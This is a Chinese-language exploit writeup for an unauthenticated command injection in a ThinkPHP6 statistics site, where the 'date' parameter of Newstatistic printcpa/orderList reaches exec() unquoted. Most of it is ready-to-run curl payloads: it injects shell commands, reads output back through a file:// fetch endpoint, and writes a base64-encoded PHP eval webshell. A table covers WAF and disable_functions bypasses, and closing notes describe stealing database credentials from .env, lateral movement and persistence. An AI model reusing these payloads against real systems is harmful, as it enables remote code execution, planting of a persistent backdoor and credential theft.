# ThinkPHP6 统计站 Newstatistic::printcpa / orderList 未授权命令注入

## 0. 前置条件
- 目标 80/443 可达，ThinkPHP6 默认路由 `/Controller/action`。
- 无需任何账号 / Cookie / sign。
- 辅助：同站若有未授权 `file://` 读接口（如 `/Demo/curlPost`），可先读源码确认拼接点与真实 docroot，成功率最高。
- 关键前提：业务把 `curl ... -F text=<参数>` 拼进 `exec()`，且参数**没有加引号**包裹。

## 1. 源码事实（决定可用性）
```php
// Newstatistic.php  printcpa()
$date  = isset($data['date']) ? $data['date'] : date('Y-m-d');
...
$text3 = '...对应' . $date . '_' . $data['m'] . "报账" . $money;
exec("curl -s -X POST https://api.telegram.org/bot<TELEGRAM_TOKEN>/sendMessage"
   . " -F chat_id='<CHAT_ID>' -F text=" . $text3);

// Newstatistic.php  orderList()
$date = $data['date'];
...
exec("curl ... -F text=对应" . $date . "报账" . $money);
```
两个方法同一缺陷；`printcpa` 少依赖一个 `m` 参数，首选。`start`/`end` 若同样拼接，可作备用注入参数。

## 2. 判据（先做阴性对照）
```
GET /Newstatistic/zzz
→ 404，正文「方法不存在:app\controller\Newstatistic->zzz()」
```
证明控制器/路由真实可达，后续 200 不是统一兜底页。

基线：
```
GET /Newstatistic/printcpa?date=2026-11-12
→ 200，约 40~50KB，body 为 Telegram sendDocument/sendMessage 的异常 JSON
  {"ok":false,"error_code":401,...}
```
这只证明"流程走到了 exec"，**不等于注入成立**。注入成立的唯一判据是落盘文件的回读内容。

## 3. 复现步骤
```bash
T=http://<HOST>

# 3.1 注入执行 id 并写到 web 可访问目录
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/Newstatistic/printcpa?date=2026-11-12%3Bid%3E/home/mm_stat/public/excel/pwn.txt%3B"
# 期望 200 48xxx

# 3.2 直读回显
curl -s "$T/excel/pwn.txt"
# uid=1000(nginx) gid=1000(nginx) groups=1000(nginx)

# 3.3 独立第二通道回读（证明不是 web 层缓存/伪 200）
curl -g -s "$T/Demo/curlPost?url=file:///home/mm_stat/public/excel/pwn.txt&header[]=X-Test:%20a&data=abc"
```

URL 编码要点：`;` → `%3B`、`>` → `%3E`、空格 → `%20`、`|` → `%7C`。

## 4. 固化会话（webroot 可写即 RCE）
```bash
# <?php eval($_POST["cmd"]);?>
curl -s -o /dev/null -w '%{http_code}\n' \
  "$T/Newstatistic/printcpa?date=2026-11-12%3Becho%20PD9waHAgZXZhbCgkX1BPU1RbImNtZCJdKTs/Pg==%7Cbase64%20-d%3E/home/mm_stat/public/excel/x.php%3B"

curl -s -o /dev/null -w '%{http_code}\n' "$T/excel/x.php"     # 200 空体 = 已落盘
curl -s -d 'cmd=id;uname -a' "$T/excel/x.php"
# uid=1000(nginx) ... / Linux 3.10.0-1160.102.1.el7.x86_64
```
若目标目录不可写，改为写 `/tmp/x.php` 再用 file:// 读通道或 LFI 执行；或写站点已有的可写上传/日志目录。

## 5. 常见失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 200 但回读 404 | docroot 猜错 | 读 nginx vhost `root` / `.env` 确认，常见 `/home/<user>/public` |
| 写文件失败 | nginx 用户无目录写权限 | 换 /tmp、日志目录、上传目录；或写 `.user.ini`/已存在可写文件 |
| 注入被 302/报错吞掉 | date 做了日期格式校验 | 保留合法前缀 `2026-11-12;`；改打 start/end 参数 |
| 200 但 body 很短 | WAF/前置过滤拦了 `;` | 换 `%0A`、`$()`、反引号、`%7C` |
| payload 截断 | `>`/`|` 未编码 | 全量 URL 编码 |
| 写马 200 但执行报错/空 | nginx 只放行 index.php、或 disable_functions 禁 eval/exec | 换 `.phtml`/`.php5`；或纯 PHP 文件读写（file_put_contents）不依赖 exec |
| 无回显通道 | web 目录不可直读 | 用同站 file:// 读接口回读，或带外 DNS/HTTP |

## 6. 影响与后续
- 执行身份为 nginx（uid=1000），可读 `.env`/`config/database.php` 拿数据库口令，接公网 MySQL 直连与内网横向。
- 本注入点可直接作为稳定的「脚本驻留入口」使用，不依赖上传功能与后台账号。
- 同一控制器还有 `/view`、`/topicView` 免鉴权读取与内网 MySQL 回显（另见知识条目 `thinkphp6-newstatistic-view-missing-sign-unauth-read`），可与本注入串联做数据面取证。
